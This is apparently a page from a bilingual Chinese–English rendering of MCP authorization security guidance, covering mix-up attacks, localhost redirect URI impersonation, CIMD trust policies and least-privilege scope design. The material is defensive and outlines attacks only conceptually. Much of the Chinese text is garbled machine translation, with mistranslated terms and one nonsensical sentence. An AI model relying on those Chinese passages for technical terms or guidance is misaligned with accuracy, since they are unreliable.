A MCP 客户端一般在其存在期间与许多授权服务器进行交互。 控制其中之一授权服务器的攻击者可能会试图让客户端发送由不同，诚实的授权服务器发布的授权码或令牌(混合攻击，在RFC9207第1节中描述).

[RFC9207 Section 1](https://datatracker.ietf.org/doc/html/rfc9207#section-1)

<details class="mcp-en"><summary>英文对照</summary><p>An MCP client typically interacts with many authorization servers over its lifetime. An attacker that controls one of those authorization servers may attempt to have the client send it an authorization code or token issued by a different, honest authorization server (a mix-up attack, described in RFC9207 Section 1).</p></details>

#### 缓解措施

授权响应验证通过将响应绑定到客户端重定向前记录的授权服务器上来缓解这一点，因此授权码无法在意想不到的符号端点上赎回。 单靠PKCE并不能阻止这次攻击，因为客户端将 `code_verifier` 传送到攻击者的标志性终点。 资源指标在攻击者的授权服务器在点击诚实的授权服务器之前拦截请求时，并不会有所帮助。 这种缓解依赖于诚实授权服务器排放 `iss` ;它不能提供防范诚实服务器不提供的保护。

[授权](/mcp/zh/specification/2026-07-28/basic/authorization/overview)

<details class="mcp-en"><summary>英文对照</summary><p>Authorization Response Validation mitigates this by binding the response to the authorization server the client recorded before redirecting, so the authorization code cannot be redeemed at an unintended token endpoint. PKCE alone does not prevent this attack because the client transmits the &#96;code_verifier&#96; to the attacker's token endpoint. Resource indicators do not help when the attacker's authorization server is intercepting requests before they hit the honest authorization server. This mitigation depends on honest authorization servers emitting &#96;iss&#96;; it provides no protection against an honest server that does not.</p></details>

### 本地主机重定向 URI 假名

本地和地方运行的 MCP 客户端通常使用 `localhost` 重新定向URI. 当客户端与客户端ID元数据文档进行身份识别时，元数据文档证明了对一个域的控制，但它无法证明哪个本地进程正在监听一个 `localhost` 重定向URI.

[客户端注册](/mcp/zh/specification/2026-07-28/basic/authorization/client-registration)

<details class="mcp-en"><summary>英文对照</summary><p>Native and locally-running MCP clients commonly use &#96;localhost&#96; redirect URIs. When clients identify themselves with Client ID Metadata Documents, the metadata document proves control of a domain, but it cannot prove which local process is listening on a &#96;localhost&#96; redirect URI.</p></details>

#### 风险描述

攻击者可以通过以下方式自称为任何客户：

<details class="mcp-en"><summary>英文对照</summary><p>An attacker can claim to be any client by:</p></details>

1. 提供合法客户端的元数据 URL作为他们的 `client_id`

<details class="mcp-en"><summary>英文对照</summary><p>1. Providing the legitimate client's metadata URL as their &#96;client_id&#96;</p></details>

2. 绑定在任何 `localhost` 端口，并将此地址作为方向调整\_uri

<details class="mcp-en"><summary>英文对照</summary><p>2. Binding to any &#96;localhost&#96; port, and providing that address as the redirect_uri</p></details>

3. 用户批准时通过方向接收授权码

<details class="mcp-en"><summary>英文对照</summary><p>3. Receiving the authorization code via the redirect when the user approves</p></details>

服务器会看到合法的客户端元数据文档，用户会看到合法的客户端名称，使得攻击检测变得困难。

<details class="mcp-en"><summary>英文对照</summary><p>The server will see the legitimate client's metadata document and the user will see the legitimate client's name, making attack detection difficult.</p></details>

#### 缓解措施

参见Localhost Rediction URI 风险在预期授权服务器的对策的授权规范中，包括显示额外的警告 `localhost` - 仅在授权期间重新定向 URI 并明确显示重新定向的 URI主机名。

[授权安全注意事项](/mcp/zh/specification/2026-07-28/basic/authorization/security-considerations)

<details class="mcp-en"><summary>英文对照</summary><p>See Localhost Redirect URI Risks in the authorization specification for the countermeasures expected of authorization servers, including displaying additional warnings for &#96;localhost&#96;-only redirect URIs and clearly displaying the redirect URI hostname during authorization.</p></details>

### CIMD 信托政策

接受客户端ID元数据文档的授权服务器可以应用基于域的信任政策，决定哪一个基于URL的客户端ID可以接受：用户端的用户端可以使用基于域域的用户端数据。

[客户端注册](/mcp/zh/specification/2026-07-28/basic/authorization/client-registration)

<details class="mcp-en"><summary>英文对照</summary><p>Authorization servers that accept Client ID Metadata Documents can apply domain-based trust policies to decide which URL-based client IDs to accept:</p></details>

- 信任域的许可列表(用于受保护的服务器)

<details class="mcp-en"><summary>英文对照</summary><p>- Allowlists for trusted domains (for protected servers)</p></details>

- 接受任何HTTPS `client_id` (用于打开的服务器)

<details class="mcp-en"><summary>英文对照</summary><p>- Accept any HTTPS &#96;client_id&#96; (for open servers)</p></details>

-对未知域进行身份检查

<details class="mcp-en"><summary>英文对照</summary><p>- Reputation checks for unknown domains</p></details>

-基于域龄或证书验证的限制

<details class="mcp-en"><summary>英文对照</summary><p>- Restrictions based on domain age or certificate validation</p></details>

- 突出显示CIMD和其他关联客户端主机名，以防止钓鱼

<details class="mcp-en"><summary>英文对照</summary><p>- Display the CIMD and other associated client hostnames prominently to prevent phishing</p></details>

服务器对其访问政策保持全面控制。 详情见授权规范中的信托政策以及客户身份元数据文件规范第6.4节和第6.8节。

[授权安全注意事项](/mcp/zh/specification/2026-07-28/basic/authorization/security-considerations) · [Section 6.4](https://www.ietf.org/archive/id/draft-ietf-oauth-client-id-metadata-document-00.html#section-6.4) · [Section 6.8](https://www.ietf.org/archive/id/draft-ietf-oauth-client-id-metadata-document-00.html#section-6.8)

<details class="mcp-en"><summary>英文对照</summary><p>Servers maintain full control over their access policies. See Trust Policies in the authorization specification, along with Section 6.4 and Section 6.8 of the Client ID Metadata Document specification, for more details.</p></details>

### 范围最小化

范围设计不完善，增加了象征性的折中影响，提高了用户摩擦，并模糊了审计线索。

<details class="mcp-en"><summary>英文对照</summary><p>Poor scope design increases token compromise impact, elevates user friction, and obscures audit trails.</p></details>

#### 风险描述

攻击者(通过日志泄漏，内存刮刮，或局部截取)获得一个带有宽范围( `files:*` , `db:*` , `admin:*` )的存取符，由于 MCP 服务器在 `scopes_supported` 中暴露了每个范围，客户端要求全部获得，所以在前方获得。 该符使横向数据访问，特权链条，以及困难的吊销等功能得以实现，而不对整个表面重新表示同意。

<details class="mcp-en"><summary>英文对照</summary><p>An attacker obtains (via log leakage, memory scraping, or local interception) an access token carrying broad scopes (&#96;files:*&#96;, &#96;db:*&#96;, &#96;admin:*&#96;) that were granted up front because the MCP server exposed every scope in &#96;scopes_supported&#96; and the client requested them all. The token enables lateral data access, privilege chaining, and difficult revocation without re-consenting the entire surface.</p></details>

#### 风险

- 扩大爆炸半径：被盗的宽度令牌使不相关的工具/资源进入

<details class="mcp-en"><summary>英文对照</summary><p>- Expanded blast radius: stolen broad token enables unrelated tool/resource access</p></details>

- 撤销时的摩擦更大：取消最大优先的标志会扰乱所有工作流程

<details class="mcp-en"><summary>英文对照</summary><p>- Higher friction on revocation: revoking a max-privilege token disrupts all workflows</p></details>

- 审计噪音：每次行动都用单一总括瞄准镜遮盖用户意图

<details class="mcp-en"><summary>英文对照</summary><p>- Audit noise: single omnibus scope masks user intent per operation</p></details>

- 特权链：攻击者可以立即使用高风险工具，而无需进一步的高升提示

<details class="mcp-en"><summary>英文对照</summary><p>- Privilege chaining: attacker can immediately invoke high-risk tools without further elevation prompts</p></details>

- 放弃同意：用户拒绝列出过多范围的对话

<details class="mcp-en"><summary>英文对照</summary><p>- Consent abandonment: users decline dialogs listing excessive scopes</p></details>

- 范围通货膨胀盲目：没有衡量标准，要求过于宽泛

<details class="mcp-en"><summary>英文对照</summary><p>- Scope inflation blindness: lack of metrics makes over-broad requests normalised</p></details>

#### 缓解措施

实施渐进的、最不优惠的范围模式：

<details class="mcp-en"><summary>英文对照</summary><p>Implement a progressive, least-privilege scope model:</p></details>

- 最小初始范围集(例如 `mcp:tools-basic` )，只包含低风险发现/读取操作

<details class="mcp-en"><summary>英文对照</summary><p>- Minimal initial scope set (e.g., &#96;mcp:tools-basic&#96;) containing only low-risk discovery/read operations</p></details>

- 首次尝试开展特殊行动时通过有针对性的 `WWW-Authenticate` `scope="..."` 挑战而增加升降

<details class="mcp-en"><summary>英文对照</summary><p>- Incremental elevation via targeted &#96;WWW-Authenticate&#96; &#96;scope="..."&#96; challenges when privileged operations are first attempted</p></details>

- 下限可容忍性：服务器应接受缩小范围标志;认证服务器 可以 发布请求范围子集

<details class="mcp-en"><summary>英文对照</summary><p>- Down-scoping tolerance: server should accept reduced scope tokens; auth server MAY issue a subset of requested scopes</p></details>

服务器指导：

<details class="mcp-en"><summary>英文对照</summary><p>Server guidance:</p></details>

- 排除范围挑战;避免退回完整目录

<details class="mcp-en"><summary>英文对照</summary><p>- Emit precise scope challenges; avoid returning the full catalog</p></details>

- 日志高程事件(请求的镜面、已授予的子集)，并附有相关标识

<details class="mcp-en"><summary>英文对照</summary><p>- Log elevation events (scope requested, granted subset) with correlation IDs</p></details>

服务器在确定哪些范围包括：

<details class="mcp-en"><summary>英文对照</summary><p>Servers have flexibility in determining which scopes to include:</p></details>

- 最小方法：只包括触发错误的特定操作所需的范围。

<details class="mcp-en"><summary>英文对照</summary><p>- Minimum approach: Include only the scopes required for the specific operation that triggered the error.</p></details>

-建议的办法：包括当前行动所需的范围以及通常合作的相关范围，以减少逐步增加的授权回合。

<details class="mcp-en"><summary>英文对照</summary><p>- Recommended approach: Include the scopes required for the current operation along with related scopes that commonly work together, to reduce the number of step-up authorization rounds.</p></details>

- 扩展方法：包括当前操作所需的范围、相关范围以及服务器预计客户端在不久的将来可能需要的任何其他范围。

<details class="mcp-en"><summary>英文对照</summary><p>- Extended approach: Include the scopes required for the current operation, related scopes, and any other scopes the server anticipates the client may need in the near future.</p></details>

选择取决于服务器对用户体验影响和授权摩擦的评估。

<details class="mcp-en"><summary>英文对照</summary><p>The choice depends on the server's assessment of user experience impact and authorization friction.</p></details>

客户指南：

<details class="mcp-en"><summary>英文对照</summary><p>Client guidance:</p></details>

- 开始只设定基线范围(或初始 `WWW-Authenticate` 规定的基线范围)

<details class="mcp-en"><summary>英文对照</summary><p>- Begin with only baseline scopes (or those specified by initial &#96;WWW-Authenticate&#96;)</p></details>

-最近未能避免重复出现被拒范围高程循环

<details class="mcp-en"><summary>英文对照</summary><p>- Cache recent failures to avoid repeated elevation loops for denied scopes</p></details>

当初始 `WWW-Authenticate` 挑战没有 `scope` 参数时，范围选择策略指示客户端返回请求 `scopes_supported` 中列出的所有范围。 这种方法满足了 MCP 客户的通用性质，客户通常缺乏针对特定领域的知识，无法对单个范围选择做出知情决定。 请求所有可用的范围，可以让授权服务器和最终用户在同意过程中确定适当的权限，在遵循最不特权原则的同时，尽量减少用户摩擦。

[授权](/mcp/zh/specification/2026-07-28/basic/authorization/overview)

<details class="mcp-en"><summary>英文对照</summary><p>When the initial &#96;WWW-Authenticate&#96; challenge carries no &#96;scope&#96; parameter, the Scope Selection Strategy directs clients to fall back to requesting all scopes listed in &#96;scopes_supported&#96;. This approach accommodates the general-purpose nature of MCP clients, which typically lack domain-specific knowledge to make informed decisions about individual scope selection. Requesting all available scopes allows the authorization server and end-user to determine appropriate permissions during the consent process, minimizing user friction while following the principle of least privilege.</p></details>

**说明**

业务范围累积是客户端的责任。 客户端 应该 计算在启动重新授权时，将先前请求的范畴和新挑战的范畴结合，如Step-Up授权流程中描述的那样。 这使得服务器在客户范围设定方面仍然处于无状态，同时确保客户不会失去先前获得的许可。

[授权](/mcp/zh/specification/2026-07-28/basic/authorization/overview)

<details class="mcp-en"><summary>英文对照</summary><p>Scope accumulation across operations is a client-side responsibility. Clients SHOULD compute the union of previously requested scopes and newly challenged scopes when initiating re-authorization, as described in Step-Up Authorization Flow. This allows servers to remain stateless with respect to client scope sets while ensuring clients do not lose previously granted permissions.</p></details>

**说明**

等级范围：有些授权服务器定义了范围分级，如果范围更广意味着范围更窄(例如包含 `read` 的 `admin` 范围). 积累范围时，客户工会可能包含大量多余的条目。 例如，以前授予的广泛范围的标志可能用它已经暗示的狭义标志来挑战。 客户端不需要分级复制;授权服务器通常在象征性发行时使这种冗余正常化。 服务器在决定一个符号是否足以进行操作时，必须注意等级，但这不影响它们在挑战中发射的范围。

<details class="mcp-en"><summary>英文对照</summary><p>Hierarchical scopes: Some authorization servers define scope hierarchies where a broader scope implies narrower ones (for example, an &#96;admin&#96; scope that subsumes &#96;read&#96;). When accumulating scopes, the client's union may contain semantically redundant entries. For example, a token previously granted a broad scope may be challenged with a narrower one it already implies. Clients need not deduplicate hierarchically; authorization servers typically normalize such redundancy during token issuance. Servers, for their part, must account for hierarchy when deciding whether a token is sufficient for an operation, but this does not affect the scopes they emit in a challenge.</p></details>

#### 常见错误

-在 `scopes_supported` 中公布所有可能的范围

<details class="mcp-en"><summary>英文对照</summary><p>- Publishing all possible scopes in &#96;scopes_supported&#96;</p></details>

- 使用通配符或总括瞄准镜( `*` 、 `all` 、 `full-access` )

<details class="mcp-en"><summary>英文对照</summary><p>- Using wildcard or omnibus scopes (&#96;*&#96;, &#96;all&#96;, &#96;full-access&#96;)</p></details>

- 取消无关的特权，以预先阻止未来的提示

<details class="mcp-en"><summary>英文对照</summary><p>- Bundling unrelated privileges to preempt future prompts</p></details>

- 将每个挑战的全部范围目录退回

<details class="mcp-en"><summary>英文对照</summary><p>- Returning entire scope catalog in every challenge</p></details>

- 静态范围语义变化，不进行版本化

<details class="mcp-en"><summary>英文对照</summary><p>- Silent scope semantic changes without versioning</p></details>

- 将声称的标语范围视为足够，而不考虑服务器侧授权逻辑

<details class="mcp-en"><summary>英文对照</summary><p>- Treating claimed scopes in token as sufficient without server-side authorization logic</p></details>

适当尽量减少影响会限制损害影响，提高审计的清晰度，并减少同意率。

<details class="mcp-en"><summary>英文对照</summary><p>Proper minimization constrains compromise impact, improves audit clarity, and reduces consent churn.</p></details>

---

[返回官方文档中文译本目录](/mcp/official) · [MCP 专题](/mcp/intro)
